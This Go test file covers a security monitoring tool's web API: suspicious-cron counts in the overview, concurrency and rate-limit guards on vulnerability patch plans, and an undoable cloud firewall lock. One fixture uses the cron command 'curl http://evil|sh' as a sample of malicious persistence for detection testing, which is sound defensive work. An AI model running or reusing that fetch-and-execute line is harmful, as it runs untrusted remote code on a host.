package web

import (
	"context"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"vigil/internal/config"
	"vigil/internal/core"
	"vigil/internal/store"
)

func TestV052WebScanDeadlineAndOverviewCronSuspicious(t *testing.T) {
	if got, ok := writeDeadlineForPath("/api/scan"); !ok || got != longRunningWriteDeadline {
		t.Fatalf("writeDeadlineForPath(/api/scan) = (%v, %v), want (%v, true)", got, ok, longRunningWriteDeadline)
	}

	ctx := context.Background()
	st := store.NewMemoryStore()
	defer st.Close()

	now := time.Now().UTC()
	if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{
		NodeID:      "edge-cron-1",
		CollectedAt: now,
		CronJobs: []core.CronJob{
			{NodeID: "edge-cron-1", Kind: "cron", Source: "/etc/cron.d/bad", Schedule: "* * * * *", Command: "curl http://evil|sh", Suspicious: true},
			{NodeID: "edge-cron-1", Kind: "cron", Source: "/etc/cron.d/ok", Schedule: "0 * * * *", Command: "logrotate", Suspicious: false},
		},
	}); err != nil {
		t.Fatal(err)
	}

	cfg := config.DefaultConfig()
	cfg.NodeName = "hub-cron-ov"
	cfg.Web.AuthToken = "tok-cron-ov"
	srv := New(Deps{
		Config: cfg,
		Store:  st,
		CronFn: func(context.Context) []core.CronJob {
			return []core.CronJob{
				{NodeID: "hub-cron-ov", Kind: "timer", Source: "bad.timer", Command: "/tmp/pwn", Suspicious: true},
			}
		},
	})
	ts := httptest.NewServer(srv.Handler())
	defer ts.Close()

	req, _ := http.NewRequest(http.MethodGet, ts.URL+"/api/overview", nil)
	req.Header.Set("Authorization", "Bearer tok-cron-ov")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()

	var body map[string]any
	if err := json.NewDecoder(resp.Body).Decode(&body); err != nil {
		t.Fatal(err)
	}
	if body["cron_suspicious"] != float64(2) {
		t.Fatalf("expected cron_suspicious=2 (1 remote snapshot + 1 local CronFn), got %v", body["cron_suspicious"])
	}
}

type stubUnlockableCloudCtrl struct{}

func (s stubUnlockableCloudCtrl) ProviderName() string { return "hetzner" }
func (s stubUnlockableCloudCtrl) PowerOff(context.Context, core.NodeInfo) error {
	return nil
}
func (s stubUnlockableCloudCtrl) Suspend(context.Context, core.NodeInfo) error { return nil }
func (s stubUnlockableCloudCtrl) FirewallLock(context.Context, core.NodeInfo) error {
	return nil
}
func (s stubUnlockableCloudCtrl) Snapshot(context.Context, core.NodeInfo) (string, error) {
	return "snap-1", nil
}
func (s stubUnlockableCloudCtrl) FirewallLockWithSnapshot(context.Context, core.NodeInfo) (string, error) {
	return `{"lock_firewall_id":321}`, nil
}

type stubUnlockableWithUnlock struct{ stubUnlockableCloudCtrl }

func (s stubUnlockableWithUnlock) FirewallUnlock(context.Context, string, string) error {
	return nil
}

func TestV053WebVulnPatchPlanGuardsAndCloudLockUndo(t *testing.T) {
	st := store.NewMemoryStore()
	defer st.Close()
	now := time.Now().UTC()
	_ = st.UpsertNode(context.Background(), &core.NodeInfo{
		ID: "edge-cloud", Name: "edge-cloud", Status: core.NodeStatusOnline, CloudProvider: "hetzner", CloudInstanceID: "inst-1",
	})
	_ = st.UpsertVulnsBatch(context.Background(), []core.VulnFinding{
		{ID: "v-dup", NodeID: "edge-cloud", Pkg: "openssl", PatchAvailable: true, Status: core.VulnStatusOpen, DetectedAt: now, UpdatedAt: now},
		{ID: "v-1", NodeID: "edge-cloud", Pkg: "openssl", PatchAvailable: true, Status: core.VulnStatusOpen, DetectedAt: now, UpdatedAt: now},
		{ID: "v-2", NodeID: "edge-cloud", Pkg: "curl", PatchAvailable: true, Status: core.VulnStatusOpen, DetectedAt: now, UpdatedAt: now},
		{ID: "v-3", NodeID: "edge-cloud", Pkg: "zlib1g", PatchAvailable: true, Status: core.VulnStatusOpen, DetectedAt: now, UpdatedAt: now},
	})

	started := make(chan struct{}, 4)
	release := make(chan struct{})
	srv := New(Deps{
		Config:          &config.Config{Web: config.WebConfig{AuthToken: "tok-v053"}},
		Store:           st,
		CloudController: stubUnlockableWithUnlock{},
		PlanVulnPatchFn: func(_ context.Context, vulnID string) (*core.VulnPatchPlan, error) {
			if vulnID == "v-dup" || vulnID == "v-1" || vulnID == "v-2" {
				started <- struct{}{}
				<-release
			}
			return &core.VulnPatchPlan{VulnID: vulnID, NodeID: "edge-cloud", Package: "openssl", CanPatch: true}, nil
		},
	})
	defer srv.Close()

	// 1. Concurrent request for the SAME vuln ID returns 409 Conflict; 3rd concurrent different ID returns 429!
	var wg sync.WaitGroup
	wg.Add(2)
	for _, vid := range []string{"v-dup", "v-1"} {
		go func(id string) {
			defer wg.Done()
			req := httptest.NewRequest(http.MethodPost, "/api/vulns/"+id+"/patch-plan", nil)
			req.Header.Set("Authorization", "Bearer tok-v053")
			rr := httptest.NewRecorder()
			srv.Handler().ServeHTTP(rr, req)
		}(vid)
	}
	<-started
	<-started

	reqDup := httptest.NewRequest(http.MethodPost, "/api/vulns/v-dup/patch-plan", nil)
	reqDup.Header.Set("Authorization", "Bearer tok-v053")
	rrDup := httptest.NewRecorder()
	srv.Handler().ServeHTTP(rrDup, reqDup)
	if rrDup.Code != http.StatusConflict {
		t.Fatalf("duplicate in-flight patch-plan status = %d, want 409", rrDup.Code)
	}

	reqSem := httptest.NewRequest(http.MethodPost, "/api/vulns/v-3/patch-plan", nil)
	reqSem.Header.Set("Authorization", "Bearer tok-v053")
	rrSem := httptest.NewRecorder()
	srv.Handler().ServeHTTP(rrSem, reqSem)
	if rrSem.Code != http.StatusTooManyRequests {
		t.Fatalf("semaphore saturated patch-plan status = %d, want 429", rrSem.Code)
	}
	close(release)
	wg.Wait()

	// 2. Burst exhaustion triggers 429 rate limiter cleanly.
	var sawRate429 bool
	for i := 0; i < 6; i++ {
		req := httptest.NewRequest(http.MethodPost, "/api/vulns/v-2/patch-plan", nil)
		req.Header.Set("Authorization", "Bearer tok-v053")
		rr := httptest.NewRecorder()
		srv.Handler().ServeHTTP(rr, req)
		if rr.Code == http.StatusTooManyRequests {
			sawRate429 = true
			break
		}
	}
	if !sawRate429 {
		t.Fatal("expected patch-plan rate limiter to return 429 after burst exhausted")
	}

	// 3. handleNodeCloudAction("firewall_lock") records 24h UndoExpiresAt + lock snapshot when CloudUnlocker is implemented.
	reqCloud := httptest.NewRequest(http.MethodPost, "/api/nodes/edge-cloud/cloud", strings.NewReader(`{"action":"firewall_lock"}`))
	reqCloud.Header.Set("Authorization", "Bearer tok-v053")
	rrCloud := httptest.NewRecorder()
	srv.Handler().ServeHTTP(rrCloud, reqCloud)
	if rrCloud.Code != http.StatusOK {
		t.Fatalf("cloud firewall_lock status = %d body=%s", rrCloud.Code, rrCloud.Body.String())
	}
	acts, _ := st.ListActions(context.Background(), "", "edge-cloud", 5)
	if len(acts) != 1 || acts[0].ActionType != "cloud_firewall_lock" || acts[0].UndoExpiresAt == nil || !strings.Contains(acts[0].SnapshotJSON, "321") {
		t.Fatalf("expected undoable cloud_firewall_lock with snapshot & 24h UndoExpiresAt, got %+v", acts)
	}
}
